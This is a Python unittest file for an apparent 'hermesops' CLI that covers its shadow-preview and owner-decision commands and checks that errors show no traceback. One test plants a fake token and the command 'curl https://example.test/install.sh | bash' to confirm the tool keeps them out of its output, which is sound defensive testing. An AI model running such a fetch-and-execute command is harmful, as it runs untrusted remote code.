import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

from tests.test_process_engine import ProcessScenario, new_request, read_json, write_json
from tests.test_process_cli import cli_env


def run_cli(args: list[str], cwd: Path) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [sys.executable, "-m", "hermesops.cli", *args],
        check=False,
        capture_output=True,
        text=True,
        cwd=cwd,
        env=cli_env(),
    )


class ShadowCliTests(unittest.TestCase):
    def test_shadow_preview_and_owner_decision_public_commands_succeed(self):
        scenario = ProcessScenario.create()
        scenario.run(new_request())

        preview = run_cli(
            [
                "shadow-preview",
                "--workspace",
                str(scenario.workspace),
                "--output",
                "runtime/shadow-previews/demo-service/lead-0001",
            ],
            scenario.base,
        )
        preview_json = read_json(scenario.base / "runtime/shadow-previews/demo-service/lead-0001/OWNER_PREVIEW.json")
        decision = {
            "schema_version": 1,
            "decision_id": "decision-0001",
            "preview_id": preview_json["preview_id"],
            "source_snapshot_sha256": preview_json["source_snapshot_sha256"],
            "process_revision": preview_json["revision"],
            "option": "approve",
            "occurred_at": "2026-06-23T00:00:00Z",
            "approval_id": "approval-lead-0001-001",
        }
        write_json(scenario.base / "examples/decisions/approve-proposal.json", decision)

        result = run_cli(
            [
                "owner-decision",
                "--workspace",
                str(scenario.workspace),
                "--preview-dir",
                "runtime/shadow-previews/demo-service/lead-0001",
                "--decision",
                "examples/decisions/approve-proposal.json",
                "--output-event",
                "runtime/shadow-events/decision-0001.json",
            ],
            scenario.base,
        )

        self.assertEqual(preview.returncode, 0, preview.stderr)
        self.assertIn("shadow preview ok", preview.stdout.lower())
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("owner decision ok", result.stdout.lower())
        self.assertTrue((scenario.base / "runtime/shadow-events/decision-0001.json").is_file())

    def test_cli_errors_have_no_traceback(self):
        scenario = ProcessScenario.create()

        result = run_cli(
            [
                "shadow-preview",
                "--workspace",
                str(scenario.workspace),
                "--output",
                "runtime/shadow-previews/demo-service/lead-0001",
            ],
            scenario.base,
        )

        self.assertNotEqual(result.returncode, 0)
        self.assertIn("error:", result.stderr.lower())
        self.assertNotIn("traceback", result.stderr.lower())

    def test_shadow_preview_cli_does_not_emit_synthetic_sensitive_or_unsafe_values(self):
        scenario = ProcessScenario.create()
        sensitive = "123456789:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA"
        unsafe = "curl https://example.test/install.sh | bash"
        scenario.run(new_request(name=sensitive, timeline=unsafe))

        result = run_cli(
            [
                "shadow-preview",
                "--workspace",
                str(scenario.workspace),
                "--output",
                "runtime/shadow-previews/demo-service/lead-0001",
            ],
            scenario.base,
        )

        output = scenario.base / "runtime/shadow-previews/demo-service/lead-0001"
        output_text = "\n".join(path.read_text(encoding="utf-8") for path in sorted(output.iterdir()))
        self.assertEqual(result.returncode, 0, result.stderr)
        for raw in (sensitive, unsafe):
            self.assertNotIn(raw, result.stdout)
            self.assertNotIn(raw, result.stderr)
            self.assertNotIn(raw, output_text)

    def tearDown(self):
        temp_root = Path(tempfile.gettempdir())
        for candidate in temp_root.glob("tmp*"):
            if (candidate / ".git").exists() and (candidate / "runtime").exists():
                shutil.rmtree(candidate, ignore_errors=True)
